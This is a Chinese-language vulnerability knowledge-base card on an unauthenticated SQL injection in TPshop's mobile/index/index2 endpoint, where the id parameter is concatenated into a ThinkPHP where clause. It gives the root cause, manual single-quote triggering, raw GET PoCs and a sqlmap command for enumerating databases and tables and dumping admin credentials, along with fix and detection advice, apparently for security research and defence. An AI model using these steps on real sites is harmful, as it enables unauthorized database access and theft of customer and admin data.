---
id: web-generic-sqli-tpshop-mobile-index2-id-where-concat
title: TPshop 前台 mobile/index/index2 的 id 参数未过滤直拼 where 字符串：未授权 SQL 注入，sqlmap 直取库表
type: scenario
domain: web
path: web/generic/sqli
technique: tpshop-mobile-index2-id-where-string-injection
tags:
- php
- thinkphp
- sqli
- where-clause
- code-audit
- cms
- ecommerce
- unauth
- injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1252
  verified_at: '2026-12-14T13:49:43+08:00'
  notes: 已对照原文核对 index2() 源码、单引号 1064 报错回显与 sqlmap 命令/截图；原文未明确标注受影响版本区间，未设置 affected_versions
url: /docs/web/generic/sqli/web-generic-sqli-tpshop-mobile-index2-id-where-concat/
draft: false
kb_aliases:
- TPshop 前台 SQL 注入
- mobile/index/index2 注入
- ThinkPHP I('get.id') where 字符串拼接注入
- tpshop 未授权注入
---

## 一句话结论

TPshop（基于 ThinkPHP 的开源商城）前台移动端控制器 `/mobile/index/index2` 把 `I('get.id')` 原样拼进字符串 where 条件 `'id='.$id`，该页面无需登录即可访问，未授权请求 `/mobile/index/index2/id/1'` 即触发 SQL 报错，把 `id` 标为 `1*` 交给 sqlmap 可枚举当前库（tpshop3.0）与全部表。

## 原理

- **入口**：`Application/mobile/Controller/Index.php::index2()` 先取 `$id = I('get.id')`、`$role = I('get.role')`；`$role` 为真时执行 `M('industry_template')->where('id='.$id)->field(...)->find()`，否则 `$id` 为真时执行 `M('mobile_template')->where('id='.$id)->field(...)->find()`，两个分支都是把用户输入直接字符串拼进 where。
- **sink 为什么危险**：ThinkPHP 的 `I()` 只做默认过滤（如 htmlspecialchars），不做 SQL 转义；`where()` 接收字符串时按原始 SQL 条件片段拼进最终语句，不做参数绑定。`id` 值中带单引号即可闭合/破坏条件，改变 SQL 语义。
- **成立边界**：mobile 模块首页方法无鉴权，攻击者无需任何会话；`id`（或 `role`）非空即进入拼接分支；数据库为 MySQL（sqlmap 指定 `--dbms "mysql"`，报错为 PDOException 1064）。
- **报错回显**：传入 `id/1'` 时页面直接输出 `[10501] PDOException ... SQLSTATE[42000]: Syntax error ... near '' LIMIT 1'`，说明拼接发生在模板查询的 `where('id='.$id)` 处（模板表查询末尾自带 LIMIT 1）。

## 触发条件

- 目标为 TPshop 商城（ThinkPHP MVC，`/mobile/index/index2` 路由可达）。
- `id` 参数非空（或 `role` 参数为真进入 industry_template 分支），值中注入单引号等 SQL 片段。
- 修复前版本对 `I('get.id')` 未做数字转换/转义；文章修复方案为 `I('get.id/d')` 强制转整数。

## 利用步骤

1. 直接访问 `http://<target>/mobile/index/index2/id/1` 确认页面正常返回（模板渲染的商品列表页）。
2. 访问 `http://<target>/mobile/index/index2/id/1'`，页面返回 PDOException 1064 SQL 语法错误，确认 `id` 被拼入 SQL。
3. 用 sqlmap 对 `id` 参数打注入标记：`sqlmap -u "http://<target>/mobile/index/index2/id/1*" --random-agent --batch --dbms "mysql"`，识别出布尔盲注（`AND 2328=2328`）、时间盲注（`AND SLEEP(5)`）等注入类型。
4. `--current-db` 取当前库（文章环境为 tpshop3.0）。
5. `-D tpshop3.0 --tables` 枚举表（tp_admin、tp_goods 等），继续 dump 管理员口令、订单等敏感表。

## PoC

```
GET /mobile/index/index2/id/1* HTTP/1.1
Host: <target>

# 手工确认（报错回显）
GET /mobile/index/index2/id/1' HTTP/1.1
Host: <target>
```

`1*` 为 sqlmap 注入标记；`1'` 用于手工触发 1064 报错。

## 变体与关联

- `role` 参数为真时走 `M('industry_template')->where('id='.$id)` 分支，同样是字符串拼接注入面；`role=1&id=1'` 可直接命中。
- 库内同产品注入卡均为供应商后台入口（ajaxGoodsList 的 brand_id/key_word where 拼接、orderby 排序注入、delGoodsImages 的 DELETE 注入、订单 order_sn 数字型注入），需要登录态；本卡是前台 mobile 模块未授权入口，触发条件与 PoC 不同。
- 修复方式：`I('get.id/d')` 强制数字；更彻底应使用数组条件 `where(['id'=>$id])` 或参数绑定。

## 检测与防御

- 检测：审计 ThinkPHP 代码中 `where('id='.$id)` 形式的字符串拼接，尤其是 `I('get.xxx')` 直接入 where 的控制器；访问日志关注 `/mobile/index/index2/id/` 后带单引号、`and`、`sleep` 的请求与 sqlmap UA。
- 防御：数字参数用 `I('.../d')`/intval 强制转换；where 条件改数组形式或参数绑定；升级/修补 TPshop 前台控制器，不要依赖 WAF 拦截。
